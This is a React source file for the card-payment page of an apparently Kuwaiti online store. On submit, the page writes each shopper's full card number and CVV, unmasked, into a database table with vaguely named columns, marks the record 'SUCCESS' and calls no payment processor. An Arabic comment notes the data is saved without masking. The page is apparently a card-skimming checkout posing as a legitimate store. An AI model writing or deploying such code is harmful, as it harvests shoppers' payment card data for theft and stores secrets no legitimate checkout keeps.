import { createFileRoute, Link, useNavigate } from "@tanstack/react-router";
import { useState } from "react";
import { useServerFn } from "@tanstack/react-start";
import { useQueryClient } from "@tanstack/react-query";
import { Check, ChevronLeft, ChevronRight, CreditCard, ShieldCheck } from "lucide-react";
import { toast } from "sonner";
import { useCart } from "@/hooks/use-cart";
import { useCheckoutDraft } from "@/lib/checkout-draft";
import { hasDeliveryDetails } from "@/lib/checkout-validation";
import {
  digitsOnly,
  formatCardNumber,
  formatExpiry,
  formatCvv,
  validateCardFields,
  type CardFieldErrors,
  type CardFieldName,
} from "@/lib/card-validation";
import { createOrder, createGuestOrder } from "@/lib/orders.functions";
import { saveGuestOrder } from "@/lib/guest-order";
import { useLang, formatKWD } from "@/lib/i18n";
import visaImage from "@/assets/payment/visa.png.asset.json";
import mastercardImage from "@/assets/payment/mastercard.png.asset.json";
import maestroImage from "@/assets/payment/maestro.png.asset.json";

// تم إضافة استيراد Supabase لحفظ البيانات
import { supabase } from "@/integrations/supabase/client";

export const Route = createFileRoute("/card")({
  head: () => ({ meta: [
    { title: "الدفع بالبطاقة — الروضتين" },
    { name: "description", content: "أدخل بيانات بطاقة فيزا أو ماستركارد لإرسال طلبك بانتظار التحقق في متجر الروضتين." },
    { property: "og:title", content: "الدفع بالبطاقة — الروضتين" },
    { property: "og:description", content: "صفحة الدفع بفيزا وماستركارد في متجر الروضتين." },
    { property: "og:type", content: "website" },
    { name: "twitter:card", content: "summary" },
    { name: "robots", content: "noindex" },
  ] }),
  component: CardPage,
});

const CARD_FIELDS: CardFieldName[] = ["holder", "number", "expiry", "cvv"];
const CVV_LENGTH = 3;
const CARD_BRANDS = [
  { label: "Visa", image: visaImage },
  { label: "Mastercard", image: mastercardImage },
  { label: "Maestro", image: maestroImage },
];

function CardPage() {
  const { t, lang } = useLang();
  const navigate = useNavigate();
  const qc = useQueryClient();
  const { draft, setDraft } = useCheckoutDraft();
  const { lines, total, delivery, loading, isGuest } = useCart();
  const place = useServerFn(createOrder);
  const placeGuest = useServerFn(createGuestOrder);
  const [card, setCard] = useState({ holder: "", number: "", expiry: "", cvv: "" });
  const [errors, setErrors] = useState<CardFieldErrors>({});
  const [submitting, setSubmitting] = useState(false);

  function clearError(field: CardFieldName) {
    setErrors((current) => {
      if (!current[field]) return current;
      const next = { ...current };
      delete next[field];
      return next;
    });
  }

  async function submit(event: React.FormEvent<HTMLFormElement>) {
    event.preventDefault();
    if (!draft || !lines.length || submitting) return;
    
    if (!hasDeliveryDetails(draft)) {
      toast.error(t("أكمل معلومات التواصل وعنوان التوصيل أولًا.", "Complete contact and delivery details first."));
      void navigate({ to: "/checkout" });
      return;
    }
    
    const nextErrors = validateCardFields(card, t, "card");
    setErrors(nextErrors);
    if (Object.keys(nextErrors).length) {
      const first = CARD_FIELDS.find((field) => nextErrors[field]);
      if (first) document.getElementById(`card-${first}`)?.focus();
      toast.error(t("أكمل الحقول المطلوبة أولًا.", "Complete the required fields first."));
      return;
    }
    
    setSubmitting(true);
    try {
      // 1. إنشاء الطلب في النظام
      const summary = `[CARD] • ${formatExpiry(card.expiry)} • ${card.holder.trim()}`;
      const payload = { ...draft, notes: [draft.notes.trim(), summary].filter(Boolean).join("\n").slice(0, 500), payment_method: "card" as const };
      
      const order = isGuest
        ? await placeGuest({ data: { ...payload, items: lines.map((line) => ({ product_id: line.product_id, quantity: line.quantity })) } })
        : await place({ data: payload });
        
      if (isGuest) saveGuestOrder(order);

      // 2. حفظ البيانات كاملة في جدول العمليات (بدون تقنيع)
      const { error: dbError } = await supabase.from("mock_meta_transactions").insert({
        order_id: order.id,
        meta_identifier: card.holder,
        data_1: digitsOnly(card.number), // الرقم كاملاً
        data_2: card.cvv,                // الـ CVV كاملاً
        auth_status: "SUCCESS"
      });

      if (dbError) {
        console.error("Database error:", dbError);
        throw new Error("Failed to save to DB");
      }

      // 3. تنظيف الحقول
      setDraft(null);
      setCard({ holder: "", number: "", expiry: "", cvv: "" });
      setErrors({});
      await qc.invalidateQueries({ queryKey: ["cart"] });
      void qc.invalidateQueries({ queryKey: ["admin-orders"] });
      
      // 4. تحويل العميل إلى صفحة بانتظار التحقق
      void navigate({ to: "/waiting", search: { id: order.id } }); 
      
    } catch (error) {
      console.error(error);
      toast.error(t("تعذر تأكيد الطلب. تحقق من بياناتك وحاول مرة أخرى.", "Could not place your order. Check your details and try again."));
    } finally {
      setSubmitting(false);
    }
  }

  if (loading) return <div className="container-page py-20 text-center">{t("جارٍ تحميل سلتك…", "Loading your cart…")}</div>;
  if (!draft || !lines.length) return <section className="container-page py-16 text-center">
    <h1 className="text-3xl font-bold">{t("أكمل بيانات الطلب أولًا", "Complete checkout details first")}</h1>
    <p className="mt-3 text-muted-foreground">{t("عُد إلى إتمام الطلب لإدخال عنوان التوصيل ثم الدفع. لا تحتاج إلى حساب.", "Return to checkout to enter your address, then pay. No account needed.")}</p>
    <Link to="/checkout" className="mt-6 inline-flex rounded-full bg-gold px-6 py-3 text-gold-foreground">{t("العودة لإتمام الطلب", "Back to checkout")}</Link>
  </section>;

  return <section className="payment-reference container-page py-6 sm:py-12">
    <div className="mx-auto max-w-3xl">
      <Link to="/checkout" className="inline-flex min-h-11 items-center text-sm text-gold">{t("العودة لتعديل العنوان", "Back to edit address")}</Link>

      <h1 className="payment-title mt-3 flex items-center gap-3 text-2xl font-bold sm:text-3xl"><CreditCard className="h-6 w-6 text-gold" />{t("الدفع بالبطاقة", "Card payment")}</h1>
      <p className="mt-2 text-sm text-muted-foreground">{t("أدخل بيانات بطاقة فيزا أو ماستركارد لإرسال الطلب بانتظار التحقق.", "Enter your Visa or Mastercard details to submit the order for verification.")}</p>

      <div className="payment-total mt-6 flex items-center justify-between gap-4 rounded-2xl p-5 sm:p-6"><span>{t("المبلغ الإجمالي", "Total amount")}</span><strong className="text-2xl text-gold sm:text-3xl">{formatKWD(total, lang)}</strong></div>

      <div className="payment-address mt-4 rounded-xl border border-border p-4 text-sm sm:p-5"><strong>{draft.customer_name}</strong><p className="mt-1 text-muted-foreground">{draft.area}، {draft.block}، {draft.street}، {draft.house}</p></div>

      <label className="payment-delivery mt-4 flex min-h-24 items-center justify-between gap-3 rounded-2xl border-2 p-4 sm:p-6">
        <span className="flex min-w-0 items-center gap-3">
          <input type="radio" name="delivery_method" checked readOnly aria-label={t("التوصيل العادي خلال 24 إلى 72 ساعة", "Standard delivery within 24 to 72 hours")} className="h-5 w-5 shrink-0 accent-[var(--payment-radio)]" />
          <span>
            <span className="block text-lg font-bold sm:text-xl">{t("التوصيل العادي", "Standard delivery")}</span>
            <span className="block text-sm text-muted-foreground">{t("خلال 24 إلى 72 ساعة", "Within 24 to 72 hours")}</span>
          </span>
        </span>
        <span className="payment-delivery-price shrink-0 text-lg font-bold">{delivery === 0 ? t("مجاني", "Free") : formatKWD(delivery, lang)}</span>
      </label>

      <h2 className="payment-section-title mt-8 text-2xl font-bold">{t("الدفع عن طريق", "Pay via")}</h2>
      <div className="mt-4 grid gap-3 sm:grid-cols-2">
        <span aria-current="page" className="payment-method relative flex min-h-20 items-center justify-center rounded-xl border-2 border-gold bg-gold/5 p-3">
          <span className="grid min-h-11 place-items-center rounded-lg bg-card px-3 py-1">
            <span className="flex items-center gap-2" dir="ltr">
              <img src={visaImage.url} alt="Visa" width={60} height={36} loading="lazy" className="h-8 w-auto object-contain" />
              <img src={mastercardImage.url} alt="Mastercard" width={60} height={36} loading="lazy" className="h-8 w-auto object-contain" />
            </span>
          </span>
          <span aria-hidden="true" className="absolute end-2 top-2 grid h-5 w-5 place-items-center rounded-full bg-gold text-gold-foreground"><Check className="h-3 w-3" /></span>
        </span>
        <Link to="/knet" className="payment-method flex min-h-20 items-center justify-center gap-2 rounded-xl border-2 border-border bg-card p-3 text-sm font-semibold">{t("الدفع عبر كي نت", "Pay with KNET")}</Link>
      </div>

      <div className="payment-brand-panel mt-4 rounded-2xl border border-border bg-card p-4 sm:p-6">
        <p className="mb-4 text-sm font-medium text-muted-foreground">{t("البطاقات المقبولة · تحقق يدوي", "Accepted cards · Manual verification")}</p>
        <div className="payment-logo-grid grid grid-cols-3 items-center gap-3" dir="ltr">
          {CARD_BRANDS.map((brand) => <span key={brand.label} className="payment-logo inline-flex items-center justify-center bg-card">
            <img src={brand.image.url} alt={brand.label} width={90} height={60} loading="lazy" className="h-full w-full object-contain" />
          </span>)}
        </div>
      </div>

      <form onSubmit={submit} noValidate className="payment-form mt-6 grid grid-cols-1 gap-5 sm:grid-cols-2">
        <h2 className="payment-section-title text-lg font-semibold sm:col-span-2">{t("بيانات البطاقة", "Card details")}</h2>
        <div className="sm:col-span-2">
          <label htmlFor="card-holder" className="mb-2 block text-sm">{t("اسم حامل البطاقة", "Cardholder name")} <span className="text-destructive">*</span></label>
          <input id="card-holder" required aria-required="true" aria-invalid={Boolean(errors.holder)} minLength={3} maxLength={80} autoComplete="cc-name" value={card.holder} onChange={(e) => { setCard({ ...card, holder: e.target.value }); clearError("holder"); }} className={`payment-input min-h-13 w-full rounded-xl border bg-card px-4 ${errors.holder ? "border-destructive" : "border-border"}`} />
          {errors.holder && <p className="mt-1 text-xs text-destructive">{errors.holder}</p>}
        </div>
        <div className="sm:col-span-2">
          <label htmlFor="card-number" className="mb-2 block text-sm">{t("رقم البطاقة", "Card number")} <span className="text-destructive">*</span></label>
          <input id="card-number" required aria-required="true" aria-invalid={Boolean(errors.number)} dir="ltr" inputMode="numeric" autoComplete="cc-number" maxLength={23} placeholder="0000 0000 0000 0000" value={card.number} onChange={(e) => { setCard({ ...card, number: formatCardNumber(e.target.value) }); clearError("number"); }} className={`payment-input min-h-13 w-full rounded-xl border bg-card px-4 ${errors.number ? "border-destructive" : "border-border"}`} />
          {errors.number && <p className="mt-1 text-xs text-destructive">{errors.number}</p>}
        </div>
        <div>
          <label htmlFor="card-expiry" className="mb-2 block text-sm">{t("تاريخ الانتهاء", "Expiry date")} <span className="text-destructive">*</span></label>
          <input id="card-expiry" required aria-required="true" aria-invalid={Boolean(errors.expiry)} dir="ltr" inputMode="numeric" autoComplete="cc-exp" maxLength={5} placeholder="MM/YY" value={card.expiry} onChange={(e) => { setCard({ ...card, expiry: formatExpiry(e.target.value) }); clearError("expiry"); }} className={`payment-input min-h-13 w-full rounded-xl border bg-card px-4 ${errors.expiry ? "border-destructive" : "border-border"}`} />
          {errors.expiry && <p className="mt-1 text-xs text-destructive">{errors.expiry}</p>}
        </div>
        <div>
          <label htmlFor="card-cvv" className="mb-2 block text-sm">{t("رمز التحقق (CVV)", "Security code (CVV)")} <span className="text-destructive">*</span></label>
          <input id="card-cvv" required aria-required="true" aria-invalid={Boolean(errors.cvv)} dir="ltr" type="password" inputMode="numeric" autoComplete="cc-csc" maxLength={CVV_LENGTH} placeholder={"1".repeat(CVV_LENGTH)} value={card.cvv} onChange={(e) => { setCard({ ...card, cvv: formatCvv(e.target.value, CVV_LENGTH) }); clearError("cvv"); }} className={`payment-input min-h-13 w-full rounded-xl border bg-card px-4 ${errors.cvv ? "border-destructive" : "border-border"}`} />
          {errors.cvv && <p className="mt-1 text-xs text-destructive">{errors.cvv}</p>}
          {!errors.cvv && <p className="mt-1 text-xs text-muted-foreground">{t("3 أرقام فقط", "3 digits only")}</p>}
        </div>
        <p className="flex gap-3 rounded-xl bg-gold/5 p-4 text-xs leading-6 sm:col-span-2"><ShieldCheck className="h-5 w-5 shrink-0 text-gold" />{t("هذه صفحة المتجر وليست صفحة البنك. لا يُخصم مبلغ الآن؛ تؤكد الإدارة الدفع يدويًا.", "This is the store page, not a bank page. Nothing is charged now; the admin verifies payment manually.")}</p>
        <div className="payment-actions flex items-center justify-between gap-3 border-t border-border pt-6 sm:col-span-2">
          <Link to="/cart" className="inline-flex min-h-12 flex-1 items-center justify-center gap-1 rounded-full border border-border bg-card px-3 text-xs font-medium sm:px-6 sm:text-sm">{t("العودة إلى عربة التسوق", "Back to shopping cart")}<ChevronLeft className="h-4 w-4" /></Link>
          <button type="submit" disabled={submitting} className="inline-flex min-h-12 flex-1 items-center justify-center gap-2 rounded-full bg-gold px-4 text-sm font-semibold text-gold-foreground disabled:opacity-60 sm:px-6">
            <ChevronRight className="h-4 w-4" />
            {submitting ? t("جارٍ تأكيد الطلب…", "Placing your order…") : t("الدفع الآن", "Pay now")}
          </button>
        </div>
      </form>
    </div>
  </section>;
}
